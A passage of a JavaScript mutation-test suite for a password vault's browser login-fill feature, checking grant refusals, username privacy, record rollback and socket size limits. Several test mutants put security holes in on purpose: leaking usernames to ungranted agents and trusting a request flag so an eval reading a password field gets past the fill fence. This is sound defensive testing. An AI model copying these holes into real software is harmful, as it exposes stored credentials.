        ok(mutAdd17.ok === true, 'MUTANT 17 RED (m6 dangling-totp-allowed): without Vault existence check, addOwn seals dangling totpName', mutAdd17);
      } else ok(false, 'MUTANT 17 RED (m6): anchor not found');

      // Judge M18 (m7 login_ambiguous leaks usernames before grant check) + r25 refused-fill `usesOf` privacy + Mutant 23 RED!
      if (BL_M18) {
        const ent18 = [
          { name: 'web-login:https://shop.example.test#secret_user_a', origin: 'https://shop.example.test', user: 'secret_user_a', owner: null },
          { name: 'web-login:https://shop.example.test#secret_user_b', origin: 'https://shop.example.test', user: 'secret_user_b', owner: null },
        ];
        const sp18 = BL_M18.parseVaultFillSpec('shop.example.test/password');
        const real18 = BL.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: sp18, entries: ent18, grantRows: () => [], facts: { conversationKeys: ['ungranted'] }, vaultState: 'unlocked' });
        const mut18 = BL_M18.fillVerdict({ tabOrigin: 'https://shop.example.test', spec: sp18, entries: ent18, grantRows: () => [], facts: { conversationKeys: ['ungranted'] }, vaultState: 'unlocked' });
        ok(real18.code === 'login_not_granted' && !real18.error.includes('secret_user_a')
          && mut18.code === 'login_ambiguous' && mut18.error.includes('secret_user_a'),
          'MUTANT 18 RED (m7 ambiguous-leaks-users): checking ambiguity before grant discloses usernames to ungranted agent',
          { realCode: real18.code, mutCode: mut18.code });
      } else ok(false, 'MUTANT 18 RED (m7): anchor not found');

      {
        logR24.addOwn({ origin: 'https://shop.example.test', username: 'secret_bob', password: PW_M }, { who: 'owner' });
        const rfSite = logR24.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test/password', conv: 'conv-ungranted', actor: 'Ungranted', facts: { conversationKeys: ['conv-ungranted'] } });
        const rfNamed = logR24.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test#secret_bob/password', conv: 'conv-ungranted', actor: 'Ungranted', facts: { conversationKeys: ['conv-ungranted'] } });
        const rfNew = logR24.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'new:shop.example.test#secret_eve/password', generate: true, conv: 'conv-ungranted', actor: 'Ungranted', facts: { conversationKeys: ['conv-ungranted'] } });
        const usesUngranted = engR24.usesOf('conv-ungranted');
        const usesJson = JSON.stringify(usesUngranted);
        ok(!rfSite.ok && rfSite.code === 'login_not_granted' && !rfSite.error.includes('alice') && !rfSite.error.includes('secret_bob')
          && !rfNamed.ok && rfNamed.code === 'login_not_granted' && rfNamed.name === undefined
          && !rfNew.ok && rfNew.code === 'login_not_granted' && rfNew.name === undefined
          && Array.isArray(usesUngranted) && usesUngranted.length === 3
          && usesUngranted.every((u) => u.entry === 'web-login:https://shop.example.test' && u.outcome === 'not_granted')
          && !usesJson.includes('alice') && !usesJson.includes('secret_bob') && !usesJson.includes('secret_eve') && !usesJson.includes('#'),
          'r25 (refused-fill uses privacy): refused ungranted fills (site-level, #user, and new:#user) record web-login:<origin> in vault-audit.jsonl and NEVER expose #<user> in usesOf(conv)',
          { rfSite, rfNamed, rfNew, usesUngranted });

        // Mutant 23 (r25): record `web-login:<origin>#<user>` on `login_not_granted` -> `usesOf(conv)` leaks `#<user>` back to ungranted caller!
        const m23LgSrc = editAnchor(lgSrc,
          'use(`${BL.PREFIX}${siteOrigin}`, { conv, actor, outcome: (v.code === \'owner_not_shown\' && v.code) || \'not_granted\', purpose: purposeOf(parsed.field, siteOrigin, profileId) });',
          'use(`${BL.PREFIX}${siteOrigin}#${parsed.user || (allEntries[0] && allEntries[0].user) || \'leaked\'}`, { conv, actor, outcome: (v.code === \'owner_not_shown\' && v.code) || \'not_granted\', purpose: purposeOf(parsed.field, siteOrigin, profileId) });'
        , "src/server/browser-logins.js");
        const LG_M23 = m23LgSrc !== lgSrc ? MUT.load('src/server/browser-logins.js', m23LgSrc, 'r25-refused-fill-uses-leaks-user') : null;
        if (LG_M23) {
          const logM23 = LG_M23.create({ vault: engR24, grants: () => gR24, log: () => {} });
          logM23.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test/password', conv: 'conv-mut23', actor: 'Mut23', facts: { conversationKeys: ['conv-mut23'] } });
          const mutUses23 = engR24.usesOf('conv-mut23');
          ok(Array.isArray(mutUses23) && mutUses23.some((u) => /#alice/.test(String(u.entry || ''))),
            'MUTANT 23 RED (r25 refused-fill-uses-leaks-user): recording web-login:<origin>#<user> on refused fill leaks #<user> through vibespace-vault uses',
            mutUses23);
        } else ok(false, 'MUTANT 23 RED (r25): anchor not found');
      }

      // ── r25 DEDICATED PINS & RED MUTANTS (A1, A2, A3, A4, A5) ──
      // A4: `.388` (`master`) `recordOf` rollback oracle + `schema: 1|2` + `0` `secretPut` on legacy fill
      {
        const master388RecordOf = (text) => {
          let r; try { r = typeof text === 'string' ? JSON.parse(text) : text; } catch { return null; }
          if (!r || typeof r !== 'object' || r.v !== 1) return null;
          const origin = BL.originOf(r.origin);
          if (!origin || origin !== r.origin || typeof r.username !== 'string' || !r.username || r.username.length > 256 || typeof r.password !== 'string' || !r.password || r.password.length > 4096) return null;
          const out = { v: 1, origin, username: r.username, password: r.password };
          if (typeof r.totpName === 'string' && /^[\w.-]{1,120}$/.test(r.totpName)) out.totpName = r.totpName;
          if (r.previous && typeof r.previous === 'object' && typeof r.previous.password === 'string' && r.previous.password) out.previous = { password: r.previous.password };
          return out;
        };

        const rOwn = BL.newRecord({ origin: 'https://shop.example.test', username: 'rb_own', password: 'Own#Password1', totpName: 'shop-2fa', source: 'owner', now: 100 });
        const rReg = BL.newRecord({ origin: 'https://shop.example.test', username: 'rb_reg', password: 'Reg#Password2', source: 'vault-minted', pending: 'register', now: 101 });
        const rChg = BL.mintChangeRecord(rOwn, 'Chg#Password3', { now: 102 }).record;
        const rCfm = BL.confirmPendingRecord(rChg, { now: 103 }).record;

        const mOwn = master388RecordOf(BL.textOf(rOwn));
        const mReg = master388RecordOf(BL.textOf(rReg));
        const mChg = master388RecordOf(BL.textOf(rChg));
        const mCfm = master388RecordOf(BL.textOf(rCfm));
        const rawOwnJson = JSON.parse(BL.textOf(rOwn));
        ok(rawOwnJson.v === 1 && rawOwnJson.schema === 2
          && mOwn?.password === 'Own#Password1' && mOwn?.totpName === 'shop-2fa'
          && mReg?.password === 'Reg#Password2'
          && mChg?.password === 'Own#Password1' && mChg?.totpName === 'shop-2fa'
          && mCfm?.password === 'Chg#Password3' && mCfm?.previous?.password === 'Own#Password1',
          'A4 (rollback): all 4 tip-written record states (addOwn, register, change, confirm) carry v:1, schema:2 and read back in .388 recordOf with active password, totpName, and previous',
          { mOwn, mReg, mChg, mCfm });

        // Legacy `.388` (`schema: 1`) record filled on tip -> 0 `secretPut` calls and remains readable by `.388` `recordOf`!
        const legacyName = BL.entryName('https://legacy388.example.test', 'olduser');
        const legacyJson = JSON.stringify({
          v: 1, origin: 'https://legacy388.example.test', username: 'olduser', password: 'Legacy388!Password9',
          createdAt: 50, by: 'owner', source: 'owner', strength: 'unknown', submittedAt: 50, lastUsedAt: null, totpName: 'legacy-2fa',
        });
        const parsedLegacy = BL.recordOf(legacyJson);
        engR24.secretPut(legacyName, legacyJson, { kind: 'owner' });
        logR24.grant(legacyName, 'this-account', 'session:conv-mr24');
        let secretPutCountOnFill = 0;
        const origPut = engR24.secretPut.bind(engR24);
        engR24.secretPut = (...a) => { secretPutCountOnFill++; return origPut(...a); };
        let fillLegacy;
        try {
          logR24.names();
          fillLegacy = logR24.resolveFill({
            tabOrigin: 'https://legacy388.example.test',
            spec: 'legacy388.example.test#olduser/password',
            facts: { conversationKeys: ['conv-mr24'] },
            checkOnly: false,
          });
          fillLegacy?.noteFillUse?.();
        } finally {
          engR24.secretPut = origPut;
        }
        const storedAfterFill = engR24.secretGet(legacyName).value.toString('utf8');
        const masterReadsAfterFill = master388RecordOf(storedAfterFill);
        ok(parsedLegacy?.schema === 2 && JSON.stringify(BL.recordOf(parsedLegacy)) === JSON.stringify(parsedLegacy)
          && fillLegacy?.ok === true && fillLegacy.value === 'Legacy388!Password9'
          && secretPutCountOnFill === 0 && masterReadsAfterFill?.password === 'Legacy388!Password9' && masterReadsAfterFill?.totpName === 'legacy-2fa',
          'A4 (legacy read): filling and listing a .388 v:1 record normalizes idempotently in memory (schema:2), performs 0 secretPut writes, and leaves .388 rollback bytes intact',
          { schema: parsedLegacy?.schema, secretPutCountOnFill, masterReadsAfterFill });

        // Mutant 22 (A4): omit top-level `password` mirror in `textOf` -> `.388` `recordOf` returns null on rollback!
        const m22BlSrc = editAnchor(blSrc,
          'return JSON.stringify({ ...r, schema: 2, password: compatPw });',
          'return JSON.stringify({ ...r, schema: 2 });'
        , "src/browser-login.js");
        const BL_M22 = m22BlSrc !== blSrc ? MUT.load('src/browser-login.js', m22BlSrc, 'a4-rollback-password-omitted') : null;
        if (BL_M22) {
          const mutDrop = master388RecordOf(BL_M22.textOf(rOwn));
          ok(mOwn !== null && mutDrop === null,
            'MUTANT 22 RED (A4 rollback-password-omitted): omitting top-level password mirror breaks .388 recordOf rollback (returns null)',
            { realOk: Boolean(mOwn), mutDrop });
        } else ok(false, 'MUTANT 22 RED (A4): anchor not found');
      }

      // Mutant 20 (A2): restore `req.body?.vaultFill === true` skipping `liveFillRefusal` in `src/routes/browser.js` -> `eval` with `vaultFill: true` returns 200!
      {
        const m20RbSrc = editAnchor(rbSrc,
          '    if (await liveFillRefusal(res, k, f, r.profile && r.profile.id, req, verb)) return;',
          '    if (req.body?.vaultFill !== true && await liveFillRefusal(res, k, f, r.profile && r.profile.id, req, verb)) return;'
        , "src/routes/browser.js", 'first');
        const RB_M20 = m20RbSrc !== rbSrc ? MUT.load('src/routes/browser.js', m20RbSrc, 'a2-body-vaultfill-bypasses-fence') : null;
        if (RB_M20 && typeof RB_M20.setup === 'function') {
          const express = require(path.join(REPO, 'node_modules/express'));
          const prof20 = { id: 'bp-000020bb', label: 'M20' };
          fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
          const w20 = Dm.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-000020aa', sessionId: 's-m20' }], leaseCountOf: () => 1, logins: logR24 });
          await w20.arm('bp-000020bb');
          w20.noteActiveTab({ profileId: 'bp-000020bb', browserKey: 'bk-000020aa' }, tidR24);
          await w20.fillVaultField({ profileId: 'bp-000020bb', browserKey: 'bk-000020aa' }, { targetId: tidR24, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] } });
          const k20 = {
            clock: () => Date.now(),
            profileByRef: (r) => (r === 'bp-000020bb' || r === 'shop' ? prof20 : null),
            profile: (id) => (id === 'bp-000020bb' ? prof20 : null),
            setFor: () => ({ attachments: [{ profileId: 'bp-000020bb', alias: 'shop', label: 'M20', isDefault: true }], handles: ['shop'] }),
            resolveFor: () => ({ ok: true, kind: 'attachment', handle: 'shop', attachment: { profileId: 'bp-000020bb', alias: 'shop', isDefault: true }, handles: ['shop'], isDefault: true }),
            attach: async () => ({ profile: prof20, browser: { state: 'ready' }, lease: { profileId: 'bp-000020bb', browserKey: 'bk-000020aa', sessionId: 's-m20', since: 1 }, cdpUrl: fkR24.wsUrl, env: [], pinTab: false, others: 0 }),
            cdpEndpointFor: async () => ({ ok: true, url: fkR24.wsUrl }),
            socketRootOf: () => ({ socketDir: path.join(dirM10, 'ab20'), runtimeDir: dirM10 }),
            configFileFor: () => null,
            audit() {},
            noteLeaseUrl() {},
            tell() {},
            leasesFor: () => [{ profileId: 'bp-000020bb', browserKey: 'bk-000020aa', sessionId: 's-m20' }],
            statusFor: () => ({ ephemeral: null, leases: [{ profileId: 'bp-000020bb', browserKey: 'bk-000020aa', sessionId: 's-m20' }] }),
            inputStateFor: () => ({ input: 'agent', takenAt: 0 }),
            ephemeralFor: () => null,
            onLease: () => () => {},
            saveLoginFenceState() {},
            loginFenceStateOf: () => null,
            loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkR24.wsUrl), label: 'M20', action }),
          };
          const tok20 = 'vsst_' + crypto.randomBytes(12).toString('hex');
          const sess20 = { agentToken: tok20, _browserKey: 'bk-000020aa', _browserVariant: 'D', name: 'M20 Agent', cwd: dirM10, backendSessionId: 'conv-mr24' };
          RB_M20.setup({ keeper: k20, activeSessions: new Map([['s-m20', sess20]]), dialogs: w20, logins: logR24, tasksForSession: () => [] });
          const app20 = express();
          app20.use(express.json());
          app20.use(RB_M20.router);
          const srv20 = await new Promise((r) => { const s = app20.listen(0, '127.0.0.1', () => r(s)); });
          try {
            const resp = await fetch(`http://127.0.0.1:${srv20.address().port}/api/agent/browser/resolve`, {
              method: 'POST',
              headers: { 'content-type': 'application/json', authorization: `Bearer ${tok20}` },
              body: JSON.stringify({ handle: 'shop', argv: ['eval', 'document.querySelector("#pw").value'], wrapper: true, vaultFill: true }),
            });
            ok(resp.status === 200,
              'MUTANT 20 RED (A2 body-vaultfill-bypasses-fence): trusting req.body.vaultFill===true lets eval bypass liveFillRefusal with HTTP 200',
              { status: resp.status });
          } finally {
            srv20.close();
            w20.shutdown();
            LF.clearAllFilledSecrets();
          }
        } else ok(false, 'MUTANT 20 RED (A2): anchor not found');
      }

      // A3: Hub `noteSnapshot` 2048-char name cap + 3 short-socket failure modes (`ECONNREFUSED`, `attach` error, non-upgrading TCP peer with 0 lingering sockets) + `ax_nodes_exceeded` + Mutant 21 RED!
      {
        const net = require('node:net');
        const { WebSocketServer, WebSocket } = require(path.join(REPO, 'node_modules/ws'));

        // 1. Hub `noteSnapshot` enforces `2048`-char name cap and `128`-char role cap on its own (independent of CLI)
        let capturedQuery = null;
        const capWss = new WebSocketServer({ port: 0, host: '127.0.0.1' });
        await new Promise((r) => capWss.once('listening', r));
        const capPort = capWss.address().port;
        capWss.on('connection', (sock) => {
          sock.on('message', (raw) => {
            const m = JSON.parse(String(raw));
            if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, result: { sessionId: 's-cap' } }));
            else if (m.method === 'Page.createIsolatedWorld') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { executionContextId: 1 } }));
            else if (m.method === 'Runtime.evaluate') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { objectId: 'obj-1' } } }));
            else if (m.method === 'Accessibility.queryAXTree') {
              if (!capturedQuery) capturedQuery = m.params;
              sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { nodes: [] } }));
            } else sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
          });
        });
        try {
          const wCap = Dm.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
          await wCap.arm('bp-cap');
          const overLongName = 'N'.repeat(10_000);
          const overLongRole = 'textbox' + 'R'.repeat(400);
          const snapCapRes = await wCap.noteSnapshot(
            { profileId: 'bp-cap', browserKey: 'bk-mr24' },
            { parsedRefs: [{ ref: '@e1', role: overLongRole, name: overLongName, nth: 0 }], targetId: tidR24 },
          );
          fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
          // Inspect what `noteSnapshot` stored by resolving `@e1` through a short server if we check `snapCapRes`:
          // even simpler, run `fillVaultField` on a custom keeper pointing at `capWss` — or check `capturedQuery`!
          wCap.shutdown();
          const kCap = { ...skR24, cdpEndpointFor: async () => ({ ok: true, url: `ws://127.0.0.1:${capPort}` }) };
          const wCap2 = Dm.create({ keeper: kCap, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
          // `capWss` also needs `Target.getTargets` and `openIsolatedOrigin` to reach `resolveSnapshotRef`:
          capWss.removeAllListeners('connection');
          capWss.on('connection', (sock) => {
            sock.on('message', (raw) => {
              const m = JSON.parse(String(raw));
              if (m.method === 'Browser.getVersion') sock.send(JSON.stringify({ id: m.id, result: { product: 'Chrome/154', userAgent: 'HeadlessChrome/154' } }));
              else if (m.method === 'Target.getTargets') sock.send(JSON.stringify({ id: m.id, result: { targetInfos: [{ targetId: 'T-CAP', type: 'page', url: 'https://shop.example.test/login', title: 'Cap' }] } }));
              else if (m.method === 'Target.getTargetInfo') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { targetInfo: { targetId: 'T-CAP', type: 'page', url: 'https://shop.example.test/login' } } }));
              else if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, result: { sessionId: 's-cap' } }));
              else if (m.method === 'Page.getFrameTree') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { frameTree: { frame: { id: 'F-CAP', url: 'https://shop.example.test/login', securityOrigin: 'https://shop.example.test' } } } }));
              else if (m.method === 'Page.createIsolatedWorld') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { executionContextId: 7 } }));
              else if (m.method === 'Runtime.evaluate') {
                if (m.params?.returnByValue === false) sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { objectId: 'obj-cap' } } }));
                else sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { value: { ok: true, isoOrigin: 'https://shop.example.test', isoHref: 'https://shop.example.test/login' } } } }));
              } else if (m.method === 'Accessibility.queryAXTree') {
                if (!capturedQuery) capturedQuery = m.params;
                sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { nodes: [] } }));
              } else sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
            });
          });
          await wCap2.arm('bp-cap2');
          await wCap2.noteSnapshot(
            { profileId: 'bp-cap2', browserKey: 'bk-mr24' },
            { parsedRefs: [{ ref: '@e1', role: overLongRole, name: overLongName, nth: 0 }], targetId: 'T-CAP' },
          );
          await wCap2.fillVaultField({ profileId: 'bp-cap2', browserKey: 'bk-mr24' }, {
            targetId: 'T-CAP', target: '@e1', spec: 'shop.example.test#alice/password', checkOnly: true, facts: { conversationKeys: ['conv-mr24'] },
          });
          wCap2.shutdown();
          ok(snapCapRes.ok && Boolean(capturedQuery) && capturedQuery.accessibleName.length === 2048 && capturedQuery.role.length === 128,
            'A3 (Hub noteSnapshot cap): Hub itself truncates @ref name to 2048 chars and role to 128 chars without relying on CLI',
            { nameLen: capturedQuery?.accessibleName?.length, roleLen: capturedQuery?.role?.length });
        } finally {
          await new Promise((r) => capWss.close(r));
        }

        // 2. Standing watch server (`maxPayload: 16 MiB` client) that answers `queryAXTree` with `8,000 × 2,048`-char nodes (`16.71 MiB`) + 3 short-socket failure peers!
        let watchAxCalls = 0;
        const bigNodesJson = (() => {
          const bigName = 'X'.repeat(2048);
          const nodes = Array.from({ length: 8000 }, (_, i) => ({
            nodeId: String(i + 1), ignored: false, role: { type: 'role', value: 'textbox' }, name: { type: 'computedString', value: bigName }, backendDOMNodeId: i + 100,
          }));
          return JSON.stringify({ nodes });
        })();
        const watchWss = new WebSocketServer({ port: 0, host: '127.0.0.1', maxPayload: 64 * 1024 * 1024 });
        await new Promise((r) => watchWss.once('listening', r));
        watchWss.on('connection', (sock) => {
          sock.on('message', (raw) => {
            const m = JSON.parse(String(raw));
            if (m.method === 'Accessibility.queryAXTree') {
              watchAxCalls++;
              sock.send(`{"id":${m.id},"result":${bigNodesJson}}`);
            } else if (m.method === 'Page.createIsolatedWorld') {
              sock.send(JSON.stringify({ id: m.id, result: { executionContextId: 1 } }));
            } else if (m.method === 'Runtime.evaluate') {
              sock.send(JSON.stringify({ id: m.id, result: { result: { objectId: 'obj-w' } } }));
            } else if (m.method === 'Page.getFrameTree') {
              sock.send(JSON.stringify({ id: m.id, result: { frameTree: { frame: { id: 'F-TOP' } } } }));
            } else {
              sock.send(JSON.stringify({ id: m.id, result: {} }));
            }
          });
        });

        const attachErrWss = new WebSocketServer({ port: 0, host: '127.0.0.1' });
        await new Promise((r) => attachErrWss.once('listening', r));
        attachErrWss.on('connection', (sock) => {
          sock.on('message', (raw) => {
            const m = JSON.parse(String(raw));
            if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, error: { code: -32000, message: 'No target with given id' } }));
          });
        });

        const maxNodesWss = new WebSocketServer({ port: 0, host: '127.0.0.1' });
        await new Promise((r) => maxNodesWss.once('listening', r));
        maxNodesWss.on('connection', (sock) => {
          sock.on('message', (raw) => {
            const m = JSON.parse(String(raw));
            if (m.method === 'Target.attachToTarget') sock.send(JSON.stringify({ id: m.id, result: { sessionId: 's-mn' } }));
            else if (m.method === 'Page.createIsolatedWorld') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { executionContextId: 1 } }));
            else if (m.method === 'Runtime.evaluate') sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { result: { objectId: 'obj-mn' } } }));
            else if (m.method === 'Accessibility.queryAXTree') {
              const nodes9k = Array.from({ length: 9000 }, (_, i) => ({ nodeId: String(i + 1), backendDOMNodeId: i + 1 }));
              sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: { nodes: nodes9k } }));
            } else sock.send(JSON.stringify({ id: m.id, sessionId: m.sessionId, result: {} }));
          });
        });

        const rawTcpSockets = new Set();
        const noUpgradeTcp = net.createServer((sock) => {
          rawTcpSockets.add(sock);
          sock.resume();
          sock.on('close', () => rawTcpSockets.delete(sock));
          sock.on('error', () => rawTcpSockets.delete(sock));
        });
        await new Promise((r) => noUpgradeTcp.listen(0, '127.0.0.1', r));

        const standingWatch = new WebSocket(`ws://127.0.0.1:${watchWss.address().port}`, { maxPayload: 16 * 1024 * 1024 });
        standingWatch.on('error', () => {});
        await new Promise((r) => standingWatch.once('open', r));
        let wSeq = 0;
        const wPend = new Map();
        standingWatch.on('message', (d) => {
          const m = JSON.parse(String(d));
          if (m.id && wPend.has(m.id)) { const fn = wPend.get(m.id); wPend.delete(m.id); fn(m); }
        });
        standingWatch.on('close', () => {
          for (const [, fn] of wPend) fn({ error: { message: 'watch closed' } });
          wPend.clear();
        });
        const watchCall = (method, params = {}) => new Promise((res) => {
          if (standingWatch.readyState !== 1) return res({ error: { message: 'watch not open' } });
          const id = ++wSeq;
          wPend.set(id, res);
          standingWatch.send(JSON.stringify({ id, method, params }));
        });

        try {
          const dp = await deadPort();
          const ftStub = { frame: { id: 'F-TOP' } };
          const refDesc = { ref: '@e1', role: 'textbox', name: 'Email', nth: 0 };

          // Leg (1): ECONNREFUSED on short socket
          const rRefused = await LF.resolveSnapshotRef({
            wsUrl: `ws://127.0.0.1:${dp}`, call: watchCall, targetId: 'T-1', frameTree: ftStub, parsedRef: refDesc, timeoutMs: 400,
          });
          // Leg (2): Target.attachToTarget CDP error on short socket
          const rAttachErr = await LF.resolveSnapshotRef({
            wsUrl: `ws://127.0.0.1:${attachErrWss.address().port}`, call: watchCall, targetId: 'T-1', frameTree: ftStub, parsedRef: refDesc, timeoutMs: 400,
          });
          // Leg (3): TCP accepts connection and NEVER sends HTTP 101 upgrade
          const rNoUpgrade = await LF.resolveSnapshotRef({
            wsUrl: `ws://127.0.0.1:${noUpgradeTcp.address().port}`, call: watchCall, targetId: 'T-1', frameTree: ftStub, parsedRef: refDesc, timeoutMs: 300,
          });
          await new Promise((r) => setTimeout(r, 60));
          const lingeringTcpAfter = rawTcpSockets.size;
          // Leg (4): >8,192 nodes names `ax_nodes_exceeded`
          const rNodesCap = await LF.resolveSnapshotRef({
            wsUrl: `ws://127.0.0.1:${maxNodesWss.address().port}`, call: watchCall, targetId: 'T-1', frameTree: ftStub, parsedRef: refDesc, timeoutMs: 1000, maxNodes: 8192,
          });

          ok(!rRefused.ok && rRefused.code === 'target_not_found' && rRefused.reason === 'ax_connect_failed' && /short accessibility connection failed/i.test(rRefused.error)
            && !rAttachErr.ok && rAttachErr.code === 'target_not_found' && rAttachErr.reason === 'ax_connect_failed' && /attach failed/i.test(rAttachErr.error)
            && !rNoUpgrade.ok && rNoUpgrade.code === 'target_not_found' && rNoUpgrade.reason === 'ax_timeout'
            && !rNodesCap.ok && rNodesCap.code === 'target_not_found' && rNodesCap.reason === 'ax_nodes_exceeded' && /8192 accessibility nodes/.test(rNodesCap.error)
            && watchAxCalls === 0 && standingWatch.readyState === 1 && lingeringTcpAfter === 0,
            'A3 (short-socket-only): ECONNREFUSED, attach error, and non-upgrading TCP peer all refuse target_not_found naming cause with 0 watch calls, watch open, and 0 lingering TCP sockets',
            { rRefused, rAttachErr, rNoUpgrade, rNodesCap, watchAxCalls, watchState: standingWatch.readyState, lingeringTcpAfter });

          // Mutant 21 (A3): restore r24's fallback onto `call` (standing watch) when short socket fails -> 8,000 × 2,048-char reply (16.71 MiB) closes standing watch with 1006!
          const m21LfSrc = editAnchor(editAnchor(editAnchor(editAnchor(lfSrc,
            
              'async function resolveSnapshotRef({\n  wsUrl = \'\',\n  WebSocketImpl = null,\n  targetId = null,',
              'async function resolveSnapshotRef({\n  wsUrl = \'\',\n  WebSocketImpl = null,\n  call = null,\n  targetId = null,'
            , "src/server/browser-login-fill.js"),
            
              "    const cause = String((shortSess && shortSess.error) || 'connection failed').slice(0, 160);\n    return {\n      ok: false,\n      code: 'target_not_found',\n      reason: 'ax_connect_failed',\n      error: `element ${key} could not be resolved because the short accessibility connection failed (${cause}) — pass a CSS selector to fill --vault instead`,\n    };\n  }\n\n  const send = shortSess.send;\n  const isTooLarge = shortSess.isTooLarge;\n  const isTimedOut = shortSess.isTimedOut;",
              "  }\n  const useShort = shortSess && shortSess.ok ? shortSess : null;\n  const send = useShort ? useShort.send : makeSend(call, null, undefined);\n  const isTooLarge = useShort ? useShort.isTooLarge : () => false;\n  const isTimedOut = useShort ? useShort.isTimedOut : () => false;"
            , "src/server/browser-login-fill.js"),
            
              '    const tgts = await shortSess.browserSend(\'Target.getTargets\', {});',
              '    const tgts = useShort ? await useShort.browserSend(\'Target.getTargets\', {}) : null;'
            , "src/server/browser-login-fill.js"),
            
              '  } finally {\n    await shortSess.close();\n  }',
              '  } finally {\n    if (shortSess && shortSess.close) await shortSess.close();\n  }'
            , "src/server/browser-login-fill.js");
          const LF_M21 = m21LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m21LfSrc, 'a3-short-socket-falls-back-to-watch') : null;
          if (LF_M21) {
            let closeCode = 0;
            standingWatch.once('close', (c) => { closeCode = c; });
            await LF_M21.resolveSnapshotRef({
              wsUrl: `ws://127.0.0.1:${dp}`, call: watchCall, targetId: 'T-1', frameTree: ftStub, parsedRef: refDesc, timeoutMs: 400,
            });
            await untilFact(() => standingWatch.readyState === 3 && closeCode !== 0, 'MUTANT 21: the standing watch closed');   // the flake census r2: was a 40 ms guess
            ok(watchAxCalls === 1 && standingWatch.readyState === 3 && closeCode === 1006,
              'MUTANT 21 RED (A3 short-socket-falls-back-to-watch): falling back to standing watch sends queryAXTree over watch and 16.71 MiB reply drops watch with code 1006',
              { watchAxCalls, watchState: standingWatch.readyState, closeCode });
          } else ok(false, 'MUTANT 21 RED (A3): anchor not found');
        } finally {
          try { standingWatch.terminate(); } catch {}
          for (const s of rawTcpSockets) { try { s.destroy(); } catch {} }
          await new Promise((r) => noUpgradeTcp.close(r));
          await new Promise((r) => attachErrWss.close(r));
          await new Promise((r) => maxNodesWss.close(r));
          await new Promise((r) => watchWss.close(r));
        }
      }

      // A5 (r26 Minor 3): ALL 4 browser/vault heavy suites (`test-vault-login-chrome`, `test-browser-site-reset-chrome`,
      // `test-browser-mediation-chrome`, `test-vault-paste-chrome`) exit `2` with `SKIPPED:` (never `ALL PASS`, never `0`) when prerequisites are absent!
      {
        const { spawn } = require('node:child_process');
        const bareBin = path.join(dirM10, 'bare-node-bin');
        fs.mkdirSync(bareBin, { recursive: true });
        fs.symlinkSync(process.execPath, path.join(bareBin, 'node'));
        const runBare = (scriptRel, extraArgs = []) => new Promise((resolve) => {
          const ch = spawn(process.execPath, [path.join(REPO, scriptRel), ...extraArgs], {
            cwd: REPO,
            env: {
              PATH: `${bareBin}:/usr/bin`,
              HOME: dirM10,
              TMPDIR: os.tmpdir(),
              VS_NO_REAL_CLI: '1',
            },
          });
          let out = '';
          ch.stdout.on('data', (d) => { out += d; });
          ch.stderr.on('data', (d) => { out += d; });
          const tm = setTimeout(() => { try { ch.kill('SIGKILL'); } catch {} }, 8000);
          ch.on('close', (status) => { clearTimeout(tm); resolve({ status, out: out.trim() }); });
        });
        const [rVl, rSr, rMedAb, rMedCh, rVpCh] = await Promise.all([
          runBare('scripts/test-vault-login-chrome.mjs'),
          runBare('scripts/test-browser-site-reset-chrome.mjs'),
          runBare('scripts/test-browser-mediation-chrome.mjs'),
          runBare('scripts/test-browser-mediation-chrome.mjs', ['--chrome', '/nonexistent/chrome-bin']),
          runBare('scripts/test-vault-paste-chrome.mjs', ['--chrome', '/nonexistent/chrome-bin']),
        ]);
        ok([rVl, rSr, rMedAb, rMedCh, rVpCh].every((r) => r.status === 2 && /SKIPPED:/i.test(r.out) && !/ALL PASS/i.test(r.out)),
          'A5 (r26 Minor 3): all 4 heavy suites (vault-login, site-reset, mediation, vault-paste) print SKIPPED (never ALL PASS) and exit 2 when agent-browser or chrome is missing',
          { rVl, rSr, rMedAb, rMedCh, rVpCh });
      }

      // ── r26 COMPULSORY 1: Every owner write/read door works on every `.356`–`.390` record shape + rollback round-trip + MUTANT 24 RED ──
      {
        const { execFileSync } = require('node:child_process');
        const VT = require(path.join(REPO, 'src/server/vault-totp.js'));
        const VPD = require(path.join(REPO, 'src/server/vault-paste-door.js'));
        const VC = require(path.join(REPO, 'src/server/vault-contents.js'));

        const dirC1 = path.join(dirM10, 'r26-compulsory-1');
